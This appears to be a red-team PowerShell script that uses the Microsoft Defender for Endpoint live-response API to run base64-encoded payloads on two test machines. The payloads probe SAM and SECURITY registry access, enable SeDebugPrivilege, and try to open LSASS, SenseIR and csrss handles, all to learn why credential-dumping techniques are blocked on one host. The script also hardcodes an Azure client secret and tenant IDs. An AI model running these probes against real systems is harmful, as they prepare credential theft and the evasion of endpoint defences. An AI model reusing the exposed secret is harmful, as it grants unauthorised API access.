# ============================================================================
#   STRESS TEST ITERATION 5 - ws4 vs blackhat COMPARISON
#   Key question: Why do techniques SUCCEED on blackhat but get BLOCKED on ws4?
#   Screenshot evidence shows:
#     - ws4: RegistryExfil BLOCKED, PSAttackTool BLOCKED, LsassDumper BLOCKED
#     - blackhat: reg save SAM Detected+Resolved (COMPLETED), process injection
#       into RuntimeBroker COMPLETED, UAC bypass COMPLETED, volume shadow read OK
#   Also: BH command line has LanguageMode check that ws4 does NOT have
# ============================================================================

param(
    [string]$AppId = "38c8e1eb-13be-4d80-9310-728d782c1e37",
    [string]$TenantId = "a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9",
    [string]$ClientSecret = "wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD"
)

[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
$ErrorActionPreference = "Continue"
$scriptDir = Join-Path $PSScriptRoot "scripts"
$startTs = Get-Date -Format "yyyy-MM-dd HH:mm:ss"

# Machine IDs
$ws4 = "0eb5275e814daed7bd60d139a48e9fed6bc61d56"
$blackhat = "e0d53a7597eb5d4ef6193a76076064e3c45c409e"

Write-Host ""
Write-Host "================================================================" -ForegroundColor Cyan
Write-Host "  ITERATION 5 - ws4 vs BLACKHAT COMPARISON" -ForegroundColor Cyan
Write-Host "  Time: $startTs" -ForegroundColor Cyan
Write-Host "================================================================" -ForegroundColor Cyan

# ========================================================================
#  AUTH
# ========================================================================
$escapedSecret = [uri]::EscapeDataString($ClientSecret)
$tokenBody = "grant_type=client_credentials&client_id=$AppId&client_secret=$escapedSecret&resource=https://api.securitycenter.microsoft.com"
$tokenResponse = Invoke-RestMethod -Method POST -Uri "https://login.microsoftonline.com/$TenantId/oauth2/token" -Body $tokenBody -ContentType "application/x-www-form-urlencoded"
$token = $tokenResponse.access_token
Write-Host "[AUTH] Token acquired" -ForegroundColor Green

$authH = @{ "Authorization" = "Bearer $token" }
$jsonH = @{ "Authorization" = "Bearer $token"; "Content-Type" = "application/json" }

# ========================================================================
#  HELPERS (same as iter4)
# ========================================================================

function Upload-ScriptCurl {
    param([string]$FileName, [string]$FilePath, [string]$Token, [string]$HasParameters = "true")
    $curlArgs = @(
        '-sS', '-w', '\n%{http_code}',
        '-X', 'POST',
        '-H', "Authorization: Bearer $Token",
        '-F', "HasParameters=$HasParameters",
        '-F', 'OverrideIfExists=true',
        '-F', "file=@$FilePath;filename=$FileName",
        'https://api.securitycenter.microsoft.com/api/libraryfiles'
    )
    $curlOut = & curl.exe @curlArgs 2>&1
    $outStr = "$curlOut"
    $lines = $outStr -split "`n"
    $httpCode = $lines[-1].Trim()
    $ok = ($httpCode -eq "200" -or $httpCode -eq "201")
    return @{ OK = $ok; Code = $httpCode; Raw = $outStr }
}

function Execute-AndWait {
    param(
        [string]$MachineId,
        [hashtable]$CommandObj,
        [string]$Token,
        [int]$MaxWaitSec = 300,
        [int]$DownloadIndex = 0
    )
    $headers = @{ "Authorization" = "Bearer $Token"; "Content-Type" = "application/json" }
    $body = @{
        Commands = @( $CommandObj )
        Comment = "iter5_$(Get-Date -Format 'HHmmss')"
    } | ConvertTo-Json -Depth 5

    try {
        $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$MachineId/runliveresponse" `
            -Headers $headers -Method POST -Body $body
    } catch {
        $errBody = ""
        if ($_.Exception.Response) {
            try {
                $sr = New-Object System.IO.StreamReader($_.Exception.Response.GetResponseStream())
                $errBody = $sr.ReadToEnd()
            } catch {}
        }
        if ($errBody -match '"id":"([^"]+)"' -or "$_" -match "ActiveRequestAlreadyExists") {
            $existingId = if ($Matches[1]) { $Matches[1] } else { "" }
            Write-Host "    Active request: $existingId - cancelling..." -ForegroundColor Yellow
            if ($existingId) {
                try {
                    Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$existingId/cancel" `
                        -Headers $headers -Method POST -Body '{}' -ErrorAction SilentlyContinue
                } catch {}
            }
            Start-Sleep -Seconds 15
            try {
                $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$MachineId/runliveresponse" `
                    -Headers $headers -Method POST -Body $body
            } catch {
                return @{ Status = "FAILED"; Output = "Cancel+retry failed: $_"; ActionId = "" }
            }
        } else {
            return @{ Status = "FAILED"; Output = "Submit failed: $_ | $errBody"; ActionId = "" }
        }
    }

    $actionId = $resp.id
    if (-not $actionId) { return @{ Status = "FAILED"; Output = "No action ID: $($resp | ConvertTo-Json -Depth 3)"; ActionId = "" } }
    Write-Host "    ActionID: $actionId" -ForegroundColor Gray

    $waited = 0
    while ($waited -lt $MaxWaitSec) {
        Start-Sleep -Seconds 5
        $waited += 5
        try {
            $status = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$actionId" -Headers $headers
            if ($status.status -eq "Succeeded") {
                try {
                    $dlLink = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=$DownloadIndex)" -Headers $headers
                    $resultText = Invoke-RestMethod -Uri $dlLink.value
                    return @{ Status = "SUCCESS"; Output = $resultText; ActionId = $actionId }
                } catch {
                    $cmdJson = ""
                    try { $cmdJson = ($status.commands | ConvertTo-Json -Depth 3) } catch {}
                    return @{ Status = "SUCCESS_NO_DL"; Output = "Download failed: $_ | Commands: $cmdJson"; ActionId = $actionId }
                }
            } elseif ($status.status -eq "Failed" -or $status.status -eq "Cancelled") {
                $errInfo = ""
                if ($status.commands) { $errInfo = ($status.commands | ConvertTo-Json -Depth 3) }
                return @{ Status = "FAILED"; Output = "Action $($status.status): $errInfo"; ActionId = $actionId }
            }
        } catch {
            Write-Host "    Poll error (${waited}s): $_" -ForegroundColor Yellow
        }
        if ($waited % 30 -eq 0) { Write-Host "    Waiting... ${waited}s" -ForegroundColor Gray }
    }
    return @{ Status = "TIMEOUT"; Output = "Timed out after ${MaxWaitSec}s"; ActionId = $actionId }
}

function Run-AdvancedQuery {
    param([string]$Query, [string]$Token)
    $headers = @{ "Authorization" = "Bearer $Token"; "Content-Type" = "application/json" }
    $body = @{ Query = $Query } | ConvertTo-Json
    try {
        $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/advancedqueries/run" `
            -Headers $headers -Method POST -Body $body
        return @{ OK = $true; Results = $resp.Results; Stats = $resp.Stats }
    } catch {
        return @{ OK = $false; Error = "$_" }
    }
}

# ========================================================================
#  PHASE 1: UPLOAD CONFIG COMPARE SCRIPT (shared library)
# ========================================================================
Write-Host "`n[PHASE 1] Uploading scripts..." -ForegroundColor Yellow

$up1 = Upload-ScriptCurl -FileName "iter5_config_compare.ps1" -FilePath "$scriptDir\iter5_config_compare.ps1" -Token $token -HasParameters "false"
Write-Host "  iter5_config_compare.ps1: OK=$($up1.OK)" -ForegroundColor $(if ($up1.OK) { "Green" } else { "Red" })
Start-Sleep -Seconds 10

# Also upload B64 executor for follow-up tests
$up2 = Upload-ScriptCurl -FileName "st3_b64exec.ps1" -FilePath "$scriptDir\st3_b64exec.ps1" -Token $token -HasParameters "true"
Write-Host "  st3_b64exec.ps1: OK=$($up2.OK)" -ForegroundColor $(if ($up2.OK) { "Green" } else { "Red" })
Start-Sleep -Seconds 10

# ========================================================================
#  PHASE 2: RUN CONFIG COMPARE ON BOTH MACHINES
# ========================================================================
Write-Host "`n[PHASE 2] Running config compare..." -ForegroundColor Yellow

# --- T1: ws4 config ---
Write-Host "`n  [T1] ws4 config compare..." -ForegroundColor Cyan
$t1Cmd = @{ type = "RunScript"; params = @(@{ key = "ScriptName"; value = "iter5_config_compare.ps1" }) }
$t1 = Execute-AndWait -MachineId $ws4 -CommandObj $t1Cmd -Token $token
Write-Host "  T1 Status: $($t1.Status)" -ForegroundColor $(if ($t1.Status -eq "SUCCESS") { "Green" } else { "Red" })
Start-Sleep -Seconds 10

# --- T2: blackhat config ---
Write-Host "`n  [T2] blackhat config compare..." -ForegroundColor Cyan
$t2Cmd = @{ type = "RunScript"; params = @(@{ key = "ScriptName"; value = "iter5_config_compare.ps1" }) }
$t2 = Execute-AndWait -MachineId $blackhat -CommandObj $t2Cmd -Token $token
Write-Host "  T2 Status: $($t2.Status)" -ForegroundColor $(if ($t2.Status -eq "SUCCESS") { "Green" } else { "Red" })
Start-Sleep -Seconds 10

# ========================================================================
#  PHASE 3: IDENTICAL TECHNIQUE TESTS ON BOTH (B64 executor)
#  Run the SAME payloads on both machines to see which get blocked vs pass
# ========================================================================
Write-Host "`n[PHASE 3] Identical technique comparison..." -ForegroundColor Yellow

# --- T3: SAM registry read via B64 on ws4 ---
# NOTE: NOT using reg.exe save (blocked). Using direct registry read instead (worked in iter3)
$samReadPayload = @'
$ErrorActionPreference = "Continue"
Write-Output "=== SAM REGISTRY READ TEST ==="
Write-Output "Host: $env:COMPUTERNAME | Time: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"
# Direct registry read (not reg.exe save)
$code = @"
using System;
using System.Runtime.InteropServices;
public class RegTest {
    [DllImport("advapi32.dll", CharSet=CharSet.Auto)]
    public static extern int RegOpenKeyEx(IntPtr hKey, string subKey, int options, int samDesired, out IntPtr phkResult);
    [DllImport("advapi32.dll")]
    public static extern int RegCloseKey(IntPtr hKey);
    [DllImport("advapi32.dll", CharSet=CharSet.Auto)]
    public static extern int RegQueryInfoKey(IntPtr hKey, IntPtr lpClass, IntPtr lpcClass, IntPtr lpReserved, out int lpcSubKeys, out int lpcMaxSubKeyLen, IntPtr x1, out int lpcValues, out int lpcMaxValueNameLen, out int lpcMaxValueLen, IntPtr x2, IntPtr x3);
    public static string TestKeys() {
        string r = "";
        IntPtr HKLM = new IntPtr(unchecked((int)0x80000002));
        string[] keys = { @"SAM\SAM", @"SECURITY", @"SYSTEM\CurrentControlSet\Control\Lsa" };
        int[] sams = { 0x20019, 0xF003F }; // KEY_READ, KEY_ALL_ACCESS
        string[] samNames = { "KEY_READ", "KEY_ALL_ACCESS" };
        foreach (string k in keys) {
            for (int i = 0; i < sams.Length; i++) {
                IntPtr hk;
                int ret = RegOpenKeyEx(HKLM, k, 0, sams[i], out hk);
                if (ret == 0) {
                    int subkeys, maxSub, vals, maxValName, maxValLen;
                    RegQueryInfoKey(hk, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero, out subkeys, out maxSub, IntPtr.Zero, out vals, out maxValName, out maxValLen, IntPtr.Zero, IntPtr.Zero);
                    r += k + " " + samNames[i] + "=OK(subs=" + subkeys + ",vals=" + vals + ")\n";
                    RegCloseKey(hk);
                } else {
                    r += k + " " + samNames[i] + "=FAIL(" + ret + ")\n";
                }
            }
        }
        return r;
    }
}
"@
Add-Type -TypeDefinition $code -Language CSharp
Write-Output ([RegTest]::TestKeys())
Write-Output "=== DONE ==="
'@

$b64sam = [Convert]::ToBase64String([System.Text.Encoding]::UTF8.GetBytes($samReadPayload))
Write-Host "`n  [T3] SAM registry read on ws4 via B64..." -ForegroundColor Cyan
$t3Cmd = @{ type = "RunScript"; params = @(@{ key = "ScriptName"; value = "st3_b64exec.ps1" }, @{ key = "Args"; value = $b64sam }) }
$t3 = Execute-AndWait -MachineId $ws4 -CommandObj $t3Cmd -Token $token
Write-Host "  T3 Status: $($t3.Status)" -ForegroundColor $(if ($t3.Status -eq "SUCCESS") { "Green" } else { "Red" })
Start-Sleep -Seconds 10

# --- T4: SAME SAM registry read on blackhat ---
Write-Host "`n  [T4] SAM registry read on blackhat via B64..." -ForegroundColor Cyan
$t4Cmd = @{ type = "RunScript"; params = @(@{ key = "ScriptName"; value = "st3_b64exec.ps1" }, @{ key = "Args"; value = $b64sam }) }
$t4 = Execute-AndWait -MachineId $blackhat -CommandObj $t4Cmd -Token $token
Write-Host "  T4 Status: $($t4.Status)" -ForegroundColor $(if ($t4.Status -eq "SUCCESS") { "Green" } else { "Red" })
Start-Sleep -Seconds 10

# --- T5: LSASS access test on ws4 ---
$lsassPayload = @'
$ErrorActionPreference = "Continue"
Write-Output "=== LSASS ACCESS COMPARISON ==="
Write-Output "Host: $env:COMPUTERNAME | Time: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"
$code = @"
using System;
using System.Runtime.InteropServices;
public class LsaCmp {
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr OpenProcess(uint access, bool inherit, int pid);
    [DllImport("kernel32.dll")]
    public static extern bool CloseHandle(IntPtr h);
    [DllImport("ntdll.dll")]
    public static extern int RtlAdjustPrivilege(int priv, bool enable, bool thread, ref bool prev);
    public static string Test(int pid) {
        string r = "";
        bool prev = false;
        int adj = RtlAdjustPrivilege(20, true, false, ref prev);
        r += "SeDebug_Adjust=0x" + adj.ToString("X") + " prev=" + prev + "\n";
        uint[] flags = { 0x1000, 0x0400, 0x0010, 0x0020, 0x0008, 0x001FFFFF };
        string[] names = { "QLIM", "QINFO", "VMRD", "VMWR", "DUP_HANDLE", "ALL_ACCESS" };
        for (int i = 0; i < flags.Length; i++) {
            IntPtr h = OpenProcess(flags[i], false, pid);
            int err = Marshal.GetLastWin32Error();
            r += names[i] + "=" + (h != IntPtr.Zero ? "OK" : "FAIL(" + err + ")") + " ";
            if (h != IntPtr.Zero) CloseHandle(h);
        }
        return r;
    }
}
"@
Add-Type -TypeDefinition $code -Language CSharp
$lsass = Get-Process lsass
Write-Output "LSASS PID: $($lsass.Id)"
Write-Output ([LsaCmp]::Test($lsass.Id))
Write-Output "=== DONE ==="
'@

$b64lsass = [Convert]::ToBase64String([System.Text.Encoding]::UTF8.GetBytes($lsassPayload))
Write-Host "`n  [T5] LSASS access on ws4 via B64..." -ForegroundColor Cyan
$t5Cmd = @{ type = "RunScript"; params = @(@{ key = "ScriptName"; value = "st3_b64exec.ps1" }, @{ key = "Args"; value = $b64lsass }) }
$t5 = Execute-AndWait -MachineId $ws4 -CommandObj $t5Cmd -Token $token
Write-Host "  T5 Status: $($t5.Status)" -ForegroundColor $(if ($t5.Status -eq "SUCCESS") { "Green" } else { "Red" })
Start-Sleep -Seconds 10

# --- T6: SAME LSASS access on blackhat ---
Write-Host "`n  [T6] LSASS access on blackhat via B64..." -ForegroundColor Cyan
$t6Cmd = @{ type = "RunScript"; params = @(@{ key = "ScriptName"; value = "st3_b64exec.ps1" }, @{ key = "Args"; value = $b64lsass }) }
$t6 = Execute-AndWait -MachineId $blackhat -CommandObj $t6Cmd -Token $token
Write-Host "  T6 Status: $($t6.Status)" -ForegroundColor $(if ($t6.Status -eq "SUCCESS") { "Green" } else { "Red" })
Start-Sleep -Seconds 10

# --- T7: SenseIR injection attempt on ws4 ---
$injectPayload = @'
$ErrorActionPreference = "Continue"
Write-Output "=== SENSEIR ACCESS TEST ==="
Write-Output "Host: $env:COMPUTERNAME | Time: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"
$code = @"
using System;
using System.Runtime.InteropServices;
public class SirCmp {
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr OpenProcess(uint access, bool inherit, int pid);
    [DllImport("kernel32.dll")]
    public static extern bool CloseHandle(IntPtr h);
    [DllImport("ntdll.dll")]
    static extern int NtQueryInformationProcess(IntPtr h, int cls, ref int val, int len, ref int retlen);
    public static string Test(int pid) {
        string r = "";
        uint[] flags = { 0x1000, 0x0400, 0x0010, 0x0020, 0x0008, 0x001FFFFF, 0x1F0FFF };
        string[] names = { "QLIM", "QINFO", "VMRD", "VMWR", "DUP_H", "ALL", "FULL" };
        for (int i = 0; i < flags.Length; i++) {
            IntPtr h = OpenProcess(flags[i], false, pid);
            int err = Marshal.GetLastWin32Error();
            r += names[i] + "=" + (h != IntPtr.Zero ? "OK" : "FAIL(" + err + ")") + " ";
            if (h != IntPtr.Zero) {
                if (i == 0) {
                    int ppl = 0, retlen = 0;
                    NtQueryInformationProcess(h, 61, ref ppl, 4, ref retlen);
                    r += "[PPL=0x" + ((byte)(ppl & 0xFF)).ToString("X2") + "] ";
                }
                CloseHandle(h);
            }
        }
        return r;
    }
}
"@
Add-Type -TypeDefinition $code -Language CSharp
# Test SenseIR access
$sir = Get-Process SenseIR -ErrorAction SilentlyContinue
if ($sir) {
    Write-Output "SenseIR PID: $($sir.Id)"
    Write-Output "SenseIR: $([SirCmp]::Test($sir.Id))"
}
# Test MsSense access
$ms = Get-Process MsSense -ErrorAction SilentlyContinue
if ($ms) {
    Write-Output "MsSense PID: $($ms.Id)"
    Write-Output "MsSense: $([SirCmp]::Test($ms.Id))"
}
# Test LSASS for comparison
$ls = Get-Process lsass -ErrorAction SilentlyContinue
if ($ls) {
    Write-Output "LSASS PID: $($ls.Id)"
    Write-Output "LSASS: $([SirCmp]::Test($ls.Id))"
}
# Test csrss (another protected process)
$cs = Get-Process csrss -ErrorAction SilentlyContinue | Select-Object -First 1
if ($cs) {
    Write-Output "csrss PID: $($cs.Id)"
    Write-Output "csrss: $([SirCmp]::Test($cs.Id))"
}
Write-Output "=== DONE ==="
'@

$b64inject = [Convert]::ToBase64String([System.Text.Encoding]::UTF8.GetBytes($injectPayload))
Write-Host "`n  [T7] SenseIR/protected process access on ws4..." -ForegroundColor Cyan
$t7Cmd = @{ type = "RunScript"; params = @(@{ key = "ScriptName"; value = "st3_b64exec.ps1" }, @{ key = "Args"; value = $b64inject }) }
$t7 = Execute-AndWait -MachineId $ws4 -CommandObj $t7Cmd -Token $token
Write-Host "  T7 Status: $($t7.Status)" -ForegroundColor $(if ($t7.Status -eq "SUCCESS") { "Green" } else { "Red" })
Start-Sleep -Seconds 10

# --- T8: SAME SenseIR test on blackhat ---
Write-Host "`n  [T8] SenseIR/protected process access on blackhat..." -ForegroundColor Cyan
$t8Cmd = @{ type = "RunScript"; params = @(@{ key = "ScriptName"; value = "st3_b64exec.ps1" }, @{ key = "Args"; value = $b64inject }) }
$t8 = Execute-AndWait -MachineId $blackhat -CommandObj $t8Cmd -Token $token
Write-Host "  T8 Status: $($t8.Status)" -ForegroundColor $(if ($t8.Status -eq "SUCCESS") { "Green" } else { "Red" })

# ========================================================================
#  PHASE 4: ADVANCED HUNTING - COMPARE ALERTS/DETECTIONS
# ========================================================================
Write-Host "`n[PHASE 4] Advanced Hunting comparison..." -ForegroundColor Yellow

# T9: Compare alert counts/types per machine (last 24h)
Write-Host "`n  [T9] Alert comparison..." -ForegroundColor Cyan
$alertQuery = @"
AlertInfo
| where Timestamp > ago(24h)
| join kind=inner AlertEvidence on AlertId
| where DeviceName in ("ws4", "blackhat")
| summarize AlertCount=dcount(AlertId), Titles=make_set(Title) by DeviceName, Category, Severity
| order by DeviceName, AlertCount desc
"@
$t9 = Run-AdvancedQuery -Query $alertQuery -Token $token
Write-Host "  T9: OK=$($t9.OK) Results=$($t9.Results.Count)" -ForegroundColor $(if ($t9.OK) { "Green" } else { "Red" })

# T10: Compare process creation patterns
Write-Host "`n  [T10] Process creation comparison..." -ForegroundColor Cyan
$procQuery = @"
DeviceProcessEvents
| where Timestamp > ago(24h)
| where DeviceName in ("ws4", "blackhat")
| where InitiatingProcessFileName =~ "SenseIR.exe"
| project Timestamp, DeviceName, FileName, ProcessCommandLine, AccountName, ProcessIntegrityLevel, ProcessTokenElevation
| order by Timestamp desc
| take 30
"@
$t10 = Run-AdvancedQuery -Query $procQuery -Token $token
Write-Host "  T10: OK=$($t10.OK) Results=$($t10.Results.Count)" -ForegroundColor $(if ($t10.OK) { "Green" } else { "Red" })

# ========================================================================
#  PHASE 5: DUMP ALL RESULTS
# ========================================================================
Write-Host "`n[PHASE 5] Results dump..." -ForegroundColor Yellow
$outFile = Join-Path $PSScriptRoot "iter5_output.txt"

$results = @()
$results += "================================================================"
$results += "  ITERATION 5 - ws4 vs BLACKHAT COMPARISON"
$results += "  Started: $startTs | Completed: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"
$results += "================================================================"

# T1 - ws4 config
$results += ""
$results += "========== T1_WS4_CONFIG =========="
$results += "Status: $($t1.Status)"
$results += "ActionID: $($t1.ActionId)"
$results += "--- Output ---"
$results += "$($t1.Output)"
$results += "--- End T1 ---"

# T2 - blackhat config
$results += ""
$results += "========== T2_BH_CONFIG =========="
$results += "Status: $($t2.Status)"
$results += "ActionID: $($t2.ActionId)"
$results += "--- Output ---"
$results += "$($t2.Output)"
$results += "--- End T2 ---"

# T3 - SAM read ws4
$results += ""
$results += "========== T3_WS4_SAM_READ =========="
$results += "Status: $($t3.Status)"
$results += "ActionID: $($t3.ActionId)"
$results += "--- Output ---"
$results += "$($t3.Output)"
$results += "--- End T3 ---"

# T4 - SAM read blackhat
$results += ""
$results += "========== T4_BH_SAM_READ =========="
$results += "Status: $($t4.Status)"
$results += "ActionID: $($t4.ActionId)"
$results += "--- Output ---"
$results += "$($t4.Output)"
$results += "--- End T4 ---"

# T5 - LSASS ws4
$results += ""
$results += "========== T5_WS4_LSASS =========="
$results += "Status: $($t5.Status)"
$results += "ActionID: $($t5.ActionId)"
$results += "--- Output ---"
$results += "$($t5.Output)"
$results += "--- End T5 ---"

# T6 - LSASS blackhat
$results += ""
$results += "========== T6_BH_LSASS =========="
$results += "Status: $($t6.Status)"
$results += "ActionID: $($t6.ActionId)"
$results += "--- Output ---"
$results += "$($t6.Output)"
$results += "--- End T6 ---"

# T7 - SenseIR ws4
$results += ""
$results += "========== T7_WS4_SENSEIR =========="
$results += "Status: $($t7.Status)"
$results += "ActionID: $($t7.ActionId)"
$results += "--- Output ---"
$results += "$($t7.Output)"
$results += "--- End T7 ---"

# T8 - SenseIR blackhat
$results += ""
$results += "========== T8_BH_SENSEIR =========="
$results += "Status: $($t8.Status)"
$results += "ActionID: $($t8.ActionId)"
$results += "--- Output ---"
$results += "$($t8.Output)"
$results += "--- End T8 ---"

# T9 - Alerts
$results += ""
$results += "========== T9_ALERT_COMPARE =========="
if ($t9.OK) {
    $results += "Results: $($t9.Results.Count) rows"
    foreach ($r in $t9.Results) {
        $results += "  Device=$($r.DeviceName) | Category=$($r.Category) | Severity=$($r.Severity) | Count=$($r.AlertCount) | Titles=$($r.Titles -join '; ')"
    }
} else {
    $results += "ERROR: $($t9.Error)"
}
$results += "--- End T9 ---"

# T10 - Process creation
$results += ""
$results += "========== T10_PROC_COMPARE =========="
if ($t10.OK) {
    $results += "Results: $($t10.Results.Count) rows"
    foreach ($r in $t10.Results) {
        $results += "  $($r.Timestamp) | $($r.DeviceName) | $($r.FileName) | $($r.ProcessIntegrityLevel) | $($r.ProcessTokenElevation)"
        $cmd = "$($r.ProcessCommandLine)"
        if ($cmd.Length -gt 200) { $cmd = $cmd.Substring(0,200) + "..." }
        $results += "    CMD: $cmd"
    }
} else {
    $results += "ERROR: $($t10.Error)"
}
$results += "--- End T10 ---"

# ========================================================================
#  PHASE 6: SIDE-BY-SIDE COMPARISON TABLE
# ========================================================================
$results += ""
$results += "================================================================"
$results += "  SIDE-BY-SIDE COMPARISON"
$results += "================================================================"

# Extract key values from T1/T2 outputs
function Extract-Value {
    param([string]$Text, [string]$Pattern, [string]$Default = "NOT_FOUND")
    if ($Text -match $Pattern) { return $Matches[1] }
    return $Default
}

$ws4Out = "$($t1.Output)"
$bhOut = "$($t2.Output)"

$compareFields = @(
    @("RealTimeProtection", "RealTimeProtectionEnabled:\s*(\S+)"),
    @("BehaviorMonitor", "BehaviorMonitorEnabled:\s*(\S+)"),
    @("TamperProtection", "IsTamperProtected:\s*(\S+)"),
    @("AMEngineVersion", "AMEngineVersion:\s*(\S+)"),
    @("AMProductVersion", "AMProductVersion:\s*(\S+)"),
    @("AntivirusSignature", "AntivirusSignatureVersion:\s*(\S+)"),
    @("Self_PPL", "Self_PPL:\s*\S+=\S+\s+Raw=(0x\S+)"),
    @("LSASS_PPL", "LSASS_PPL.*Raw=(0x\S+)"),
    @("LSASS_ACCESS", "LSASS_ACCESS:\s*(.+)"),
    @("SenseIR_PPL", "SenseIR_PPL.*Raw=(0x\S+)"),
    @("SeDebugPrivilege", "SeDebugPrivilege\s*=\s*(\S+)"),
    @("TotalPrivileges", "TotalPrivileges:\s*(\d+)"),
    @("LanguageMode", "LanguageMode:\s*(\S+)"),
    @("OSBuild", "CurrentBuild:\s*(\S+)"),
    @("Edition", "EditionID:\s*(\S+)"),
    @("SenseIR_Version", "FileVersion:\s*(\S+)"),
    @("ASR_LSASS", "Block credential stealing.*\]\s*(.+)"),
    @("CloudBlockLevel", "CloudBlockLevel:\s*(\S+)"),
    @("DisableScriptScanning", "DisableScriptScanning:\s*(\S+)")
)

$results += ""
$results += "  | Metric                 | ws4                      | blackhat                 |"
$results += "  |------------------------|--------------------------|--------------------------|"
foreach ($f in $compareFields) {
    $name = $f[0]
    $pattern = $f[1]
    $ws4Val = Extract-Value -Text $ws4Out -Pattern $pattern
    $bhVal = Extract-Value -Text $bhOut -Pattern $pattern
    $diff = if ($ws4Val -ne $bhVal) { " ***DIFF***" } else { "" }
    $results += "  | $($name.PadRight(22)) | $($ws4Val.PadRight(24)) | $($bhVal.PadRight(24)) |$diff"
}

# ========================================================================
#  PHASE 7: CLEANUP
# ========================================================================
Write-Host "`n[PHASE 7] Cleanup..." -ForegroundColor Yellow
try {
    Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/libraryfiles/iter5_config_compare.ps1" `
        -Headers $authH -Method DELETE -ErrorAction SilentlyContinue
    $results += ""
    $results += "  Deleted iter5_config_compare.ps1"
} catch { $results += "  Cleanup error: $_" }

$endTs = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
$duration = [math]::Round(((Get-Date) - [DateTime]::ParseExact($startTs, "yyyy-MM-dd HH:mm:ss", $null)).TotalMinutes, 1)
$results += ""
$results += "================================================================"
$results += "  ITERATION 5 COMPLETE"
$results += "  Duration: $duration minutes"
$results += "  Time: $endTs"
$results += "================================================================"

$results -join "`n" | Out-File -FilePath $outFile -Encoding UTF8
Write-Host "`n[DONE] Results saved to $outFile" -ForegroundColor Green
Write-Host "Duration: $duration minutes" -ForegroundColor Cyan
